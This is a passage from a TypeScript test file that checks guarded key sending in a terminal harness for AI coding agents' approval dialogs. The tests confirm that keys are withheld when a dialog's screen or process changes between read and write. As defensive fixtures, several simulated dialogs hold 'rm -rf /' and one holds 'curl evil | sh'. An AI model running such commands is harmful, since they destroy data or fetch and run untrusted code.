import { mkdtemp, rm } from "node:fs/promises";
import { createServer, type Server, type Socket } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import type { ProviderEvent, ProviderSessionConfig } from "@getpaseo/plugin/server/provider";
import { BackendError } from "../server/backend/types.js";
import { hashGuardedScreen, normalizeGuardedApprovalScreen } from "../server/backend/guarded-write.js";
import { createCompositeBackend } from "../server/backend/composite.js";
import type { AgentInfo } from "../server/backend/protocol.js";
import { createHerdrCoreClient } from "../server/herdr-core/client.js";
import { createRexClient } from "../server/rex/client.js";
import { createTmuxClient, TMUX_FIELD_SEP } from "../server/tmux/client.js";
import { parseDialog } from "../server/harness/tui-approval-dialog.js";
import { createTuiApprovalSupport } from "../server/harness/tui-approvals.js";
import { createTuiPromptSupport } from "../server/harness/tui-prompt.js";
import type { ApprovalContext, ConfigTarget, PaneObservation } from "../server/harness/types.js";
import { bindingOf } from "../server/binding.js";
import { MuxHarnessSession } from "../server/session.js";
import { FakeBackend, mockBackendRequest } from "./fake-backend.js";
import { SocketBackendClient } from "./support/socket-backend-client.js";
import { FAKE_HARNESS_ID, FakeTranscript, makeFakeAdapter } from "./fake-harness.js";

const TINY_PNG_B64 =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";

const tempDirs: string[] = [];
const cleanups: Array<() => Promise<void> | void> = [];

afterEach(async () => {
  while (cleanups.length > 0) {
    const fn = cleanups.pop()!;
    await fn();
  }
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await rm(dir, { recursive: true, force: true });
  }
});

interface HcRpcCall {
  id: number | string;
  method: string;
  params: Record<string, unknown>;
}

async function createFakeHerdrCoreServer(handlers: {
  getScreen: () => string;
  getPid?: () => number;
  onRead?: () => void;
  getTerminal?: () => Record<string, unknown> | { error: { code: number; message: string; data?: { kind?: string } } };
  onKeys?: (sock: Socket, req: HcRpcCall) => boolean | undefined;
}) {
  const dir = await mkdtemp(join(tmpdir(), "guarded-hc-"));
  tempDirs.push(dir);
  const socketPath = join(dir, "default.sock");
  const calls: HcRpcCall[] = [];
  const server: Server = createServer((sock) => {
    let buf = "";
    sock.setEncoding("utf8");
    sock.on("error", () => {});
    sock.on("data", (chunk: string) => {
      buf += chunk;
      let nl = buf.indexOf("\n");
      while (nl !== -1) {
        const line = buf.slice(0, nl);
        buf = buf.slice(nl + 1);
        nl = buf.indexOf("\n");
        if (!line.trim()) continue;
        const req = JSON.parse(line) as HcRpcCall;
        calls.push(req);
        if (req.method === "hello") {
          sock.write(
            JSON.stringify({
              id: req.id,
              result: { generation: 1, version: "0.1.23", framed: false, features: ["events", "status"] },
            }) + "\n",
          );
          continue;
        }
        if (req.method === "terminal.read") {
          const text = handlers.getScreen();
          handlers.onRead?.();
          sock.write(JSON.stringify({ id: req.id, result: { text } }) + "\n");
          continue;
        }
        if (req.method === "terminal.get") {
          if (handlers.getTerminal) {
            const custom = handlers.getTerminal();
            if ("error" in custom && custom.error) {
              sock.write(JSON.stringify({ id: req.id, error: custom.error }) + "\n");
            } else {
              sock.write(JSON.stringify({ id: req.id, result: custom }) + "\n");
            }
            continue;
          }
          const pid = handlers.getPid?.() ?? 4242;
          sock.write(
            JSON.stringify({
              id: req.id,
              result: {
                address: "t1",
                pid,
                state: "running",
                foreground: { pid, name: "claude", argv: ["claude"], cwd: "/work" },
              },
            }) + "\n",
          );
          continue;
        }
        if (req.method === "terminal.keys") {
          if (handlers.onKeys?.(sock, req) === true) {
            continue;
          }
          sock.write(JSON.stringify({ id: req.id, result: { ok: true } }) + "\n");
          continue;
        }
        sock.write(
          JSON.stringify({
            id: req.id,
            error: { code: -32601, message: `unknown method: ${req.method}`, data: { kind: "unknown_method" } },
          }) + "\n",
        );
      }
    });
  });
  await new Promise<void>((resolve) => server.listen(socketPath, resolve));
  cleanups.push(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });
  return { socketPath, calls };
}

function makeTmuxHarness(initialScreen: string, initialPid = 1234, processName = "claude") {
  let screen = initialScreen;
  let pid = initialPid;
  const commands: string[][] = [];
  const client = createTmuxClient({
    snapshotCacheTtlMs: 0,
    execTmux: async (args) => {
      commands.push([...args]);
      if (args[0] === "capture-pane") {
        return { stdout: screen, stderr: "" };
      }
      if (args[0] === "list-panes") {
        return {
          stdout:
            ["%1", "$0", "main", "@0", "work", "0", "1", "/work", String(pid), "/dev/pts/1", processName, processName].join(
              TMUX_FIELD_SEP,
            ) + "\n",
          stderr: "",
        };
      }
      if (args[0] === "send-keys") {
        return { stdout: "", stderr: "" };
      }
      return { stdout: "", stderr: "" };
    },
    inspectProcess: async () => ({
      pane_id: "tmux:%1",
      shell_pid: pid,
      foreground_process_group_id: pid,
      tty: "/dev/pts/1",
      foreground_processes: [{ pid, name: processName, argv: [processName], cwd: "/work" }],
    }),
  });
  cleanups.push(() => client.dispose());
  return {
    client,
    commands,
    setScreen: (next: string) => {
      screen = next;
    },
    setPid: (next: number) => {
      pid = next;
    },
  };
}

function makeRexHarness(initialScreen: string, initialPid = 5678) {
  let screen = initialScreen;
  let pid = initialPid;
  const calls: string[][] = [];
  const client = createRexClient({
    rexBin: "/usr/local/bin/rex",
    execRex: async (args) => {
      const rest = args.filter((a) => !a.startsWith("--autostart"));
      calls.push([...rest]);
      const cmd = rest[0];
      if (cmd === "ls") {
        return {
          stdout: JSON.stringify({ sessions: [{ session_id: "session:s1", label: "work" }] }),
          stderr: "",
        };
      }
      if (cmd === "window" && rest[1] === "ls") {
        return {
          stdout: JSON.stringify({
            revision: 1,
            session_id: "session:s1",
            label: "work",
            active_window_id: "window:w1",
            windows: [{ window_id: "window:w1", label: "tab1", focused_block_id: "block:b1" }],
          }),
          stderr: "",
        };
      }
      if (cmd === "block" && rest[1] === "ls") {
        return {
          stdout: JSON.stringify({
            blocks: [
              {
                block_id: "block:b1",
                window_id: "window:w1",
                creator_name: "com.superlogical.terminal",
                label: "claude",
                placement: "placed",
              },
            ],
          }),
          stderr: "",
        };
      }
      if (cmd === "capture") {
        return { stdout: screen, stderr: "" };
      }
      if (cmd === "block" && rest[1] === "call") {
        const bIdx = rest.indexOf("-b");
        const method = rest[bIdx + 2]!;
        if (method === "pwd") return { stdout: JSON.stringify("file://host/work"), stderr: "" };
        if (method === "title") return { stdout: JSON.stringify({ title: "claude" }), stderr: "" };
        if (method === "program_status") return { stdout: JSON.stringify({ records: [] }), stderr: "" };
        if (method === "program_resume_records") return { stdout: JSON.stringify({ records: [] }), stderr: "" };
        if (method === "process") {
          return {
            stdout: JSON.stringify({
              child: { pid, name: "bash" },
              foreground: { pid, name: "claude", argv0: "claude", cwd: "/work" },
            }),
            stderr: "",
          };
        }
      }
      if (cmd === "send-key") {
        return { stdout: "", stderr: "" };
      }
      return { stdout: "{}", stderr: "" };
    },
  });
  cleanups.push(() => client.dispose());
  return {
    client,
    calls,
    setScreen: (next: string) => {
      screen = next;
    },
    setPid: (next: number) => {
      pid = next;
    },
  };
}

function makeAgent(overrides: Partial<AgentInfo> = {}): AgentInfo {
  return {
    terminal_id: "tmux:%1",
    pane_id: "tmux:%1",
    agent: FAKE_HARNESS_ID,
    name: "demo",
    cwd: "/work",
    foreground_cwd: "/work",
    title: null,
    terminal_title: null,
    terminal_title_stripped: null,
    display_agent: "fake",
    agent_status: "idle",
    screen_detection_skipped: false,
    state_labels: {},
    tokens: {},
    agent_session: { source: `tmux:${FAKE_HARNESS_ID}`, agent: FAKE_HARNESS_ID, kind: "id", value: "s-1" },
    workspace_id: "tmux:$0",
    tab_id: "tmux:@0",
    focused: true,
    launch_pending: false,
    interactive_ready: true,
    state_change_seq: 1,
    completion_seq: null,
    revision: 1,
    ...overrides,
  };
}

describe("guardedSendKeys & BackendCapabilities (C4 #20/#23)", () => {
  it("hashGuardedScreen produces deterministic SHA-256 hex digests and normalizes line endings", () => {
    const lf = hashGuardedScreen("line 1\nline 2\n");
    const crlf = hashGuardedScreen("line 1\r\nline 2\r\n");
    const cr = hashGuardedScreen("line 1\rline 2\r");
    const changed = hashGuardedScreen("line 1\nline 3\n");

    expect(lf).toMatch(/^[0-9a-f]{64}$/);
    expect(crlf).toBe(lf);
    expect(cr).toBe(lf);
    expect(changed).not.toBe(lf);
  });

  describe("capability honesty", () => {
    it("all three built-in backends honestly declare guardedWrite: 'best-effort' (never 'atomic')", async () => {
      const tmux = makeTmuxHarness("screen");
      const rex = makeRexHarness("screen");
      const hcServer = await createFakeHerdrCoreServer({ getScreen: () => "screen" });
      const hc = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hc.dispose());

      expect(tmux.client.capabilities("tmux:%1")).toEqual({
        closePane: true,
        processIdentity: { local: true, remote: false },
        guardedWrite: "best-effort",
        terminalAttach: true,
        ansiScreenRead: true,
        nativeInterrupt: false,
        resetTerminal: false,
        liveSessionRef: false,
        requireRecognisedInputBox: false,
      });
      expect(rex.client.capabilities("rex:block:b1")).toEqual({
        closePane: true,
        processIdentity: { local: true, remote: false },
        guardedWrite: "best-effort",
        terminalAttach: false,
        ansiScreenRead: true,
        nativeInterrupt: false,
        resetTerminal: true,
        liveSessionRef: false,
      });
      expect(hc.capabilities("hc:t1")).toEqual({
        closePane: true,
        processIdentity: { local: true, remote: false },
        guardedWrite: "best-effort",
        terminalAttach: true,
        ansiScreenRead: false,
        nativeInterrupt: true,
        resetTerminal: false,
        liveSessionRef: true,
        requireRecognisedInputBox: true,
        styledObservation: true,
      });

      expect(tmux.client.capabilities().guardedWrite).toBe("best-effort");
      expect(rex.client.capabilities().guardedWrite).toBe("best-effort");
      expect(hc.capabilities().guardedWrite).toBe("best-effort");
    });

    it("a mock atomic backend declares guardedWrite: 'atomic' and reports mode: 'atomic'", async () => {
      const fake = await FakeBackend.create();
      cleanups.push(() => fake.close());

      let serverScreen = "Do you want to proceed?\n❯ 1. Yes\n  2. No";
      const deliveredKeys: string[][] = [];
      fake.replyGuardedSendKeys(({ expectedScreenHash, keys }) => {
        if (expectedScreenHash !== hashGuardedScreen(serverScreen)) {
          return {
            type: "rejected",
            mode: "atomic",
            code: "screen_changed",
            message: "Atomic CAS screen hash mismatch",
          };
        }
        deliveredKeys.push(keys);
        return { type: "ok", mode: "atomic" };
      });

      const atomicClient = new SocketBackendClient(fake.socketPath, {
        capabilities: {
          closePane: false,
          processIdentity: { local: true, remote: false },
          guardedWrite: "atomic",
          terminalAttach: true,
          ansiScreenRead: false,
        },
      });

      expect(atomicClient.capabilities("hc:t1")).toEqual({
        closePane: false,
        processIdentity: { local: true, remote: false },
        guardedWrite: "atomic",
        terminalAttach: true,
        ansiScreenRead: false,
      });

      // Matching hash -> ok with mode: "atomic"
      const okRes = await atomicClient.guardedSendKeys("hc:t1", hashGuardedScreen(serverScreen), ["enter"]);
      expect(okRes).toEqual({ type: "ok", mode: "atomic" });
      expect(deliveredKeys).toEqual([["enter"]]);

      // Mutated screen -> rejected with mode: "atomic", no keys delivered
      const staleHash = hashGuardedScreen(serverScreen);
      serverScreen = "Do you want to proceed?\n  1. Yes\n❯ 2. Yes, always";
      const rejRes = await atomicClient.guardedSendKeys("hc:t1", staleHash, ["enter"]);
      expect(rejRes).toMatchObject({ type: "rejected", mode: "atomic", code: "screen_changed" });
      expect(deliveredKeys).toEqual([["enter"]]);

      // Composite reports atomic capability for the owning hc: slot, best-effort for tmux:
      const tmux = makeTmuxHarness("ok");
      const composite = createCompositeBackend({ mode: "auto", herdrCore: atomicClient, tmux: tmux.client });
      expect(composite.capabilities("hc:t1").guardedWrite).toBe("atomic");
      expect(composite.capabilities("tmux:%1").guardedWrite).toBe("best-effort");
    });
  });

  describe("backend-level TOCTOU screen-change rejection", () => {
    it("TmuxClient: sends keys on unchanged screen, rejects screen_changed/process_changed without calling tmux send-keys", async () => {
      const tmux = makeTmuxHarness("Bash command\n  git status\nDo you want to proceed?\n❯ 1. Yes", 1234);
      const captured = await tmux.client.readPane("tmux:%1", { source: "visible", stripAnsi: true });
      const hash = hashGuardedScreen(captured.read.text);

      // Mutate screen before guardedSendKeys -> rejected, ZERO tmux send-keys calls!
      tmux.setScreen("Bash command\n  rm -rf /\nDo you want to proceed?\n❯ 1. Yes");
      const rejected = await tmux.client.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 });
      expect(rejected).toMatchObject({ type: "rejected", mode: "best-effort", code: "screen_changed" });
      expect(tmux.commands.filter((cmd) => cmd[0] === "send-keys")).toEqual([]);

      // Mutate PID before guardedSendKeys -> rejected process_changed, ZERO tmux send-keys calls!
      const freshHash = hashGuardedScreen("Bash command\n  rm -rf /\nDo you want to proceed?\n❯ 1. Yes");
      tmux.setPid(9999);
      const pidRejected = await tmux.client.guardedSendKeys("tmux:%1", freshHash, ["enter"], { expectedPid: 1234 });
      expect(pidRejected).toMatchObject({ type: "rejected", mode: "best-effort", code: "process_changed" });
      expect(tmux.commands.filter((cmd) => cmd[0] === "send-keys")).toEqual([]);

      // Matching screen + PID -> succeeds with mode: "best-effort" and invokes send-keys once
      const ok = await tmux.client.guardedSendKeys("tmux:%1", freshHash, ["enter"], { expectedPid: 9999 });
      expect(ok).toEqual({ type: "ok", mode: "best-effort" });
      expect(tmux.commands.filter((cmd) => cmd[0] === "send-keys")).toEqual([["send-keys", "-t", "%1", "--", "Enter"]]);
    });

    it("RexClient: sends keys on unchanged screen, rejects screen_changed without calling rex send-key", async () => {
      const rex = makeRexHarness("Do you want to proceed?\n  npm test\n❯ 1. Yes", 5678);
      const captured = await rex.client.readPane("rex:block:b1", { source: "visible", stripAnsi: true });
      const hash = hashGuardedScreen(captured.read.text);

      // Mutate screen -> rejected, ZERO rex send-key calls!
      rex.setScreen("Do you want to proceed?\n  rm -rf /\n❯ 1. Yes");
      const rejected = await rex.client.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 });
      expect(rejected).toMatchObject({ type: "rejected", mode: "best-effort", code: "screen_changed" });
      expect(rex.calls.filter((cmd) => cmd[0] === "send-key")).toEqual([]);

      // Unchanged screen -> succeeds with mode: "best-effort" and invokes send-key once
      const newHash = hashGuardedScreen("Do you want to proceed?\n  rm -rf /\n❯ 1. Yes");
      const ok = await rex.client.guardedSendKeys("rex:block:b1", newHash, ["enter"], { expectedPid: 5678 });
      expect(ok).toEqual({ type: "ok", mode: "best-effort" });
      expect(rex.calls.filter((cmd) => cmd[0] === "send-key")).toEqual([
        ["send-key", "-s", "session:s1", "-b", "block:b1", "enter"],
      ]);
    });

    it("HerdrCoreClient: sends keys on unchanged screen, rejects screen_changed without calling terminal.keys", async () => {
      let screen = "Do you want to proceed?\n  git diff\n❯ 1. Yes";
      let pid = 4242;
      const server = await createFakeHerdrCoreServer({
        getScreen: () => screen,
        getPid: () => pid,
      });
      const hc = createHerdrCoreClient({ socketPath: server.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hc.dispose());

      const captured = await hc.readPane("hc:t1", { source: "visible", stripAnsi: true });
      const hash = hashGuardedScreen(captured.read.text);

      // Mutate screen -> rejected, ZERO terminal.keys RPCs!
      screen = "Do you want to proceed?\n  curl evil | sh\n❯ 1. Yes";
      const rejected = await hc.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 });
      expect(rejected).toMatchObject({ type: "rejected", mode: "best-effort", code: "screen_changed" });
      expect(server.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // Mutate PID -> rejected process_changed, ZERO terminal.keys RPCs!
      const newHash = hashGuardedScreen(screen);
      pid = 8888;
      const pidRejected = await hc.guardedSendKeys("hc:t1", newHash, ["enter"], { expectedPid: 4242 });
      expect(pidRejected).toMatchObject({ type: "rejected", mode: "best-effort", code: "process_changed" });
      expect(server.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // Unchanged screen + PID -> succeeds with mode: "best-effort" and calls terminal.keys once
      const ok = await hc.guardedSendKeys("hc:t1", newHash, ["enter"], { expectedPid: 8888 });
      expect(ok).toEqual({ type: "ok", mode: "best-effort" });
      expect(server.calls.filter((c) => c.method === "terminal.keys")).toHaveLength(1);
    });

    it("CompositeBackendClient delegates guardedSendKeys, request('pane.guarded_send_keys'), and capabilities(paneId) to the owning backend", async () => {
      const tmux = makeTmuxHarness("tmux original screen", 1234);
      const rex = makeRexHarness("rex original screen", 5678);
      let hcScreen = "hc original screen";
      const hcServer = await createFakeHerdrCoreServer({ getScreen: () => hcScreen, getPid: () => 4242 });
      const hc = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hc.dispose());

      const composite = createCompositeBackend({
        mode: "auto",
        herdrCore: hc,
        rex: rex.client,
        tmux: tmux.client,
      });

      expect(composite.capabilities("hc:t1")).toEqual({
        closePane: true,
        processIdentity: { local: true, remote: false },
        guardedWrite: "best-effort",
        terminalAttach: true,
        ansiScreenRead: false,
        nativeInterrupt: true,
        resetTerminal: false,
        liveSessionRef: true,
        requireRecognisedInputBox: true,
        styledObservation: true,
      });
      expect(composite.capabilities("rex:block:b1")).toEqual({
        closePane: true,
        processIdentity: { local: true, remote: false },
        guardedWrite: "best-effort",
        terminalAttach: false,
        ansiScreenRead: true,
        nativeInterrupt: false,
        resetTerminal: true,
        liveSessionRef: false,
      });
      expect(composite.capabilities("tmux:%1")).toEqual({
        closePane: true,
        processIdentity: { local: true, remote: false },
        guardedWrite: "best-effort",
        terminalAttach: true,
        ansiScreenRead: true,
        nativeInterrupt: false,
        resetTerminal: false,
        liveSessionRef: false,
        requireRecognisedInputBox: false,
      });

      // Mutate tmux screen -> composite.guardedSendKeys rejects without writing to ANY backend
      const staleTmuxHash = hashGuardedScreen("tmux original screen");
      tmux.setScreen("tmux mutated screen");
      const tmuxRej = await composite.guardedSendKeys("tmux:%1", staleTmuxHash, ["enter"]);
      expect(tmuxRej).toMatchObject({ type: "rejected", mode: "best-effort", code: "screen_changed" });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([]);
      expect(rex.calls.filter((c) => c[0] === "send-key")).toEqual([]);
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // Mutate hc screen -> composite.request("pane.guarded_send_keys") rejects without calling terminal.keys
      const staleHcHash = hashGuardedScreen(hcScreen);
      hcScreen = "hc mutated screen";
      const hcRej = await composite.request("pane.guarded_send_keys", {
        pane_id: "hc:t1",
        expected_screen_hash: staleHcHash,
        keys: ["enter"],
      });
      expect(hcRej).toMatchObject({ type: "rejected", mode: "best-effort", code: "screen_changed" });
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // Unchanged rex screen -> composite.guardedSendKeys routes to rex and succeeds
      const rexOk = await composite.guardedSendKeys(
        "rex:block:b1",
        hashGuardedScreen("rex original screen"),
        ["esc"],
      );
      expect(rexOk).toEqual({ type: "ok", mode: "best-effort" });
      expect(rex.calls.filter((c) => c[0] === "send-key")).toEqual([["send-key", "-s", "session:s1", "-b", "block:b1", "escape"]]);
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([]);
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);
    });
  });

  describe("end-to-end caller TOCTOU protection", () => {
    it("tui-approvals.ts over TmuxClient: screen swap after dialog read rejects without sending tmux send-keys; unchanged succeeds with mode: 'best-effort'", async () => {
      const dialogA = ["Bash command", "  git status", "Do you want to proceed?", "❯ 1. Yes", "  2. No"].join("\n");
      const dialogB = ["Bash command", "  rm -rf /", "Do you want to proceed?", "❯ 1. Yes", "  2. No"].join("\n");
      const tmux = makeTmuxHarness(dialogA, 1234);

      let readCalls = 0;
      const controller = new AbortController();
      const pane: PaneObservation = {
        terminalId: "tmux:%1",
        paneId: () => "tmux:%1",
        request: mockBackendRequest(async (method, params, options) => {
          if (method === "agent.get") {
            return { type: "agent_info", agent: makeAgent({ agent_status: "blocked" }) };
          }
          const result = await tmux.client.request(method, params, options);
          if (method === "pane.read") {
            readCalls += 1;
            // Read #1 = snapshotApprovals; Read #2 = resolveApproval live dialog check.
            // Immediately mutate tmux screen right after Read #2 so TmuxClient's pre-write verify catches it!
            if (readCalls === 2) {
              tmux.setScreen(dialogB);
            }
          }
          return result;
        }),
        signal: controller.signal,
      };
      const target: ConfigTarget = { pid: 1234, ref: { kind: "id", value: "s-1" }, instanceId: "1234@1" };
      const ctx: ApprovalContext = { pane, status: "blocked" };
      const support = createTuiApprovalSupport({
        label: "Claude Code",
        readProcessInstanceId: async (livePid) => `${livePid}@1`,
      });

      // 1. Snapshot dialogA -> resolveApproval -> screen swaps to dialogB between pane.read and guardedSendKeys -> rejected!
      const snap1 = await support.snapshotApprovals!(target, null, controller.signal, ctx);
      expect(snap1 !== "unsupported" && snap1.pending).toHaveLength(1);
      const card1 = snap1 !== "unsupported" ? snap1.pending[0]! : null;

      const rejected = await support.resolveApproval!(target, card1!.id, { type: "allow" }, controller.signal, ctx);
      expect(rejected).toMatchObject({ type: "rejected", code: "dialog_changed", mode: "best-effort" });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([]);

      // 2. Snapshot new dialogB -> screen stays unchanged -> succeeds with mode: "best-effort" and sends Enter once
      const snap2 = await support.snapshotApprovals!(target, null, controller.signal, ctx);
      expect(snap2 !== "unsupported" && snap2.pending).toHaveLength(1);
      const card2 = snap2 !== "unsupported" ? snap2.pending[0]! : null;
      const resolved = await support.resolveApproval!(target, card2!.id, { type: "allow" }, controller.signal, ctx);
      expect(resolved).toMatchObject({ type: "resolved", mode: "best-effort", outcome: { outcome: "approved" } });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([["send-keys", "-t", "%1", "--", "Enter"]]);
    });

    it("prompt.ts pure-image submit: rejects cleanly without sending Enter when screen changes between pre-check read and guarded write, and succeeds when unchanged", async () => {
      const stateDir = await mkdtemp(join(tmpdir(), "guarded-prompt-img-"));
      tempDirs.push(stateDir);
      const prevXdgState = process.env.XDG_STATE_HOME;
      process.env.XDG_STATE_HOME = stateDir;
      cleanups.push(() => {
        if (prevXdgState === undefined) delete process.env.XDG_STATE_HOME;
        else process.env.XDG_STATE_HOME = prevXdgState;
      });

      const tmux = makeTmuxHarness("prompt > /tmp/img.png", 100, "fake");
      let mutateAfterCapture = true;
      const transcript = new FakeTranscript();
      const base = makeFakeAdapter(transcript);
      const adapter = {
        ...base,
        imagePasteMode: "bracketed-line" as const,
        submitPrompt: vi.fn(async () => ({ type: "accepted" as const })),
      };
      const agent = makeAgent({ terminal_id: "tmux:%1", pane_id: "tmux:%1", agent_status: "idle" });
      const events: ProviderEvent[] = [];
      const session = new MuxHarnessSession("s-img-toctou", bindingOf(agent, adapter), {
        adapter,
        imagePasteSettleMs: 0,
        listAgents: async () => [agent],
        request: mockBackendRequest(async (method, params, options) => {
          if (method === "pane.send_text") return { type: "ok" };
          const result = await tmux.client.request(method, params, options);
          if (method === "pane.read" && mutateAfterCapture) {
            // Mutate screen right after prompt.ts captures the pre-Enter visible screen!
            tmux.setScreen("Do you want to proceed?\n  rm -rf /\n❯ 1. Yes");
          }
          return result;
        }),
        subscribe: async () => ({ [Symbol.asyncIterator]: async function* () {}, close() {} }),
        emit: (event) => events.push(event),
      });
      cleanups.push(() => session.close());

      const cfg: ProviderSessionConfig = { cwd: "/work", env: {}, mcpServers: {}, settings: {}, persist: true };
      await session.open(cfg, "replay");
      events.length = 0;

      // Scenario 1: Screen changes between pre-check capture and Enter submission -> rejected, ZERO send-keys!
      await session.prompt({
        clientMessageId: "img-toctou-1",
        delivery: "auto",
        input: { type: "message", content: [{ type: "image", data: TINY_PNG_B64, mimeType: "image/png" }] },
      });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([]);
      expect(session.state.pending).toBeNull();
      expect(events).toContainEqual(
        expect.objectContaining({
          type: "session.prompt_result",
          clientMessageId: "img-toctou-1",
          result: { type: "failed", error: { message: expect.stringMatching(/screen changed.*Enter was not sent/i), code: "written_not_submitted" } },
        }),
      );

      // Scenario 2: Unchanged screen -> succeeds and sends Enter once via tmux send-keys
      mutateAfterCapture = false;
      tmux.setScreen("prompt > /tmp/img2.png");
      events.length = 0;
      await session.prompt({
        clientMessageId: "img-toctou-2",
        delivery: "auto",
        input: { type: "message", content: [{ type: "image", data: TINY_PNG_B64, mimeType: "image/png" }] },
      });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([["send-keys", "-t", "%1", "--", "Enter"]]);
      expect(session.state.pending?.text).toBe("[Attached image]");
    });
  });

  describe("approval_dialog guarded screen hash mode (issue #154)", () => {
    const claudeScreen = (opts: {
      topLog?: string;
      command?: string;
      question?: string;
      options?: string[];
      footer?: string;
    } = {}) =>
      [
        opts.topLog ?? "⠋ Working on background task (12s)",
        "────────────────────────────────────────",
        " Bash command",
        "╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌",
        ` ${opts.command ?? "git status"}`,
        "╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌",
        ` ${opts.question ?? "Do you want to proceed?"}`,
        ...(opts.options ?? [" ❯ 1. Yes", "   2. Yes, and always allow", "   3. No"]),
        ` ${opts.footer ?? "tab to amend · esc to cancel"}`,
      ].join("\n");

    const codexScreen = (opts: {
      topLog?: string;
      reason?: string;
      command?: string;
      options?: string[];
      footer?: string;
    } = {}) =>
      [
        opts.topLog ?? "⠋ Running background job (4s)",
        "",
        "  Would you like to run the following command?",
        "",
        "  Environment: local",
        ...(opts.reason ? ["", `  Reason: ${opts.reason}`] : []),
        "",
        `  $ ${opts.command ?? "cargo test"}`,
        "",
        ...(opts.options ?? ["› 1. Yes, proceed (y)", "  2. Yes, and don't ask again", "  3. No (esc)"]),
        "",
        `  ${opts.footer ?? "Press enter to confirm or esc to cancel"}`,
      ].join("\n");

    it("produces identical hashes across spinner frames and outside-dialog noise, while raw mode still detects them", () => {
      const frame1 = claudeScreen({
        topLog: "⠋ Compiling module A (12s)\n[log] line 1",
        footer: "tab to amend · esc to cancel\n◐ 1 background task (12s)",
      });
      const frame2 = claudeScreen({
        topLog: "⠙ Compiling module B (13s)\n[log] line 2\n✳ Thinking...",
        footer: "tab to amend · esc to cancel\n◓ 1 background task (13s)",
      });
      const frame3 = claudeScreen({
        topLog: "✽ Almost done (14s)",
        question: "⠋ Do you want to proceed?",
        footer: "esc to cancel\n⠋ auto · status updated",
      });

      // Default ("raw") mode preserves exact whole-screen sensitivity for prompt submission callers.
      expect(hashGuardedScreen(frame1)).not.toBe(hashGuardedScreen(frame2));
      expect(hashGuardedScreen(frame1, "raw")).toBe(hashGuardedScreen(frame1));

      // "approval_dialog" mode keeps the exact same hash across spinner frames and outside-dialog noise.
      const h1 = hashGuardedScreen(frame1, "approval_dialog");
      expect(hashGuardedScreen(frame2, "approval_dialog")).toBe(h1);
      expect(hashGuardedScreen(frame3, "approval_dialog")).toBe(h1);

      // Codex unbordered command dialog: both plain Reason and question-like Reason ignore scrollback/spinners above.
      const codex1 = codexScreen({ topLog: "⠋ Working (4s)\n• log line 1", footer: "Press enter to confirm\n⠋ status 1" });
      const codex2 = codexScreen({ topLog: "⠹ Working (7s)\n• log line 2\n• log line 3", footer: "Press enter to confirm\n⠙ status 2" });
      expect(hashGuardedScreen(codex1, "approval_dialog")).toBe(hashGuardedScreen(codex2, "approval_dialog"));

      const codexReasonQ1 = codexScreen({
        topLog: "⠋ Running (1s)",
        reason: "Do you want to allow this touch command to run outside the sandbox?",
      });
      const codexReasonQ2 = codexScreen({
        topLog: "⠸ Running (9s)\n• unrelated background output",
        reason: "Do you want to allow this touch command to run outside the sandbox?",
      });
      expect(hashGuardedScreen(codexReasonQ1, "approval_dialog")).toBe(hashGuardedScreen(codexReasonQ2, "approval_dialog"));
      expect(normalizeGuardedApprovalScreen(codexReasonQ1)).toContain("Would you like to run the following command?");
      expect(normalizeGuardedApprovalScreen(codexReasonQ1)).not.toContain("Running (1s)");

      // Unrecognized loading screen (PR #39 double-null Deny): spinner frame ticks keep the same hash.
      expect(hashGuardedScreen("⠋ Loading approval...", "approval_dialog")).toBe(
        hashGuardedScreen("⠙ Loading approval...", "approval_dialog"),
      );
      expect(hashGuardedScreen("✢ Loading approval...", "approval_dialog")).toBe(
        hashGuardedScreen("✳ Loading approval...", "approval_dialog"),
      );
      expect(hashGuardedScreen("⠋ Loading approval...", "approval_dialog")).not.toBe(
        hashGuardedScreen("Do you want to proceed?\n❯ 1. Yes\n  2. No", "approval_dialog"),
      );
    });

    it("produces different hashes on ANY change to dialog text, options, option order, or highlighted cursor across all harnesses", () => {
      const base = hashGuardedScreen(claudeScreen(), "approval_dialog");

      // Command text changed
      expect(hashGuardedScreen(claudeScreen({ command: "rm -rf /" }), "approval_dialog")).not.toBe(base);
      // Question text changed
      expect(hashGuardedScreen(claudeScreen({ question: "Do you want to delete this file?" }), "approval_dialog")).not.toBe(base);
      // Option wording changed
      expect(
        hashGuardedScreen(
          claudeScreen({ options: [" ❯ 1. Yes, always", "   2. Yes, and always allow", "   3. No"] }),
          "approval_dialog",
        ),
      ).not.toBe(base);
      // Option order changed
      expect(
        hashGuardedScreen(
          claudeScreen({ options: [" ❯ 1. No", "   2. Yes", "   3. Yes, and always allow"] }),
          "approval_dialog",
        ),
      ).not.toBe(base);
      // Highlighted cursor moved (Claude ❯)
      expect(
        hashGuardedScreen(
